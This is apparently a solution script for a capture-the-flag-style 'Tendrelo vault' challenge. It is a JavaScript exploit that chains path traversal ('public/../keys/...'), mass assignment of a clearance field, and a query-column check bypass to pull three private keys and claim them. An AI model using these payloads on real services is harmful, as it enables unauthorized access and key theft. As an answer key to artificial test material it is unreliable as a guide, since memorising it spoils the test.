// The Tendrelo vault, taken in 7 requests: 4 reads and 3 claims.
//
// Three holes, one per tier, all read off program/env/server.mjs:
//   1. files(): the "public/" prefix is checked BEFORE normalizePath(), so
//      "public/../keys/tier-01.wif" normalizes to the key file behind the public root.
//   2. account_(): every key of the body is copied onto the account unless it is a
//      prototype name, so one request also sets clearance: "custodian" for sealed().
//   3. query(): only shown[0] is validated, then every shown column is copied out of the
//      row, so a visible column first carries the hidden "_sealed" one behind it.
//
// Written in plain JavaScript inside a .ts file: no build step, no dependencies, no model
// calls, stdlib only. WIRE_OVERHEAD is 64 per request and wire counts target + body, so the
// bodies below are the shortest forms that still parse: a text literal in the query language
// ends at its closing quote, so "custody"show needs no space between them.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

const WIF = /^[1-9A-HJ-NP-Za-km-z]{50,53}$/;

async function call(path, body) {
  const init = body === undefined
    ? { method: 'GET' }
    : { method: 'POST', headers: { 'content-type': 'application/json' }, body };
  const res = await fetch(base + path, init);
  let data = null;
  try {
    data = await res.json();
  } catch {
    data = null;
  }
  return { status: res.status, data };
}

function wifOf(value) {
  return typeof value === 'string' && WIF.test(value.trim()) ? value.trim() : null;
}

// 1, 2: the key file one directory above the public root.
const first = await call('/v1/files?name=public/../keys/tier-01.wif');
const key1 = wifOf(first.data && first.data.text);

// 3, 4, 5: claim clearance with the same body that names the account, then read the sealed file.
await call('/v1/account', '{"display_name":"a","clearance":"custodian"}');
const second = await call('/v1/custody/sealed');
const key2 = wifOf(second.data && second.data.sealed && second.data.sealed.wif);

// 6: the hidden column rides behind a visible one, which is the only column that gets checked.
const third = await call('/v1/query', '{"q":"find accounts where plan=\\"custody\\"show name,_sealed"}');
const row = third.data && Array.isArray(third.data.rows) ? third.data.rows[0] : null;
const key3 = wifOf(row && row._sealed);

// 7 claim requests before this point: 2 for tier 1, 3 for tier 2, 1 for tier 3.
async function claim(tier, key) {
  if (!key) return false;
  const r = await call('/v1/claim', JSON.stringify({ tier, key }));
  return r.data !== null && r.data.correct === true;
}

const claimed = [];
if (await claim(1, key1)) claimed.push(1);
if (await claim(2, key2)) claimed.push(2);
if (await claim(3, key3)) claimed.push(3);

console.log(JSON.stringify({ claimed }));
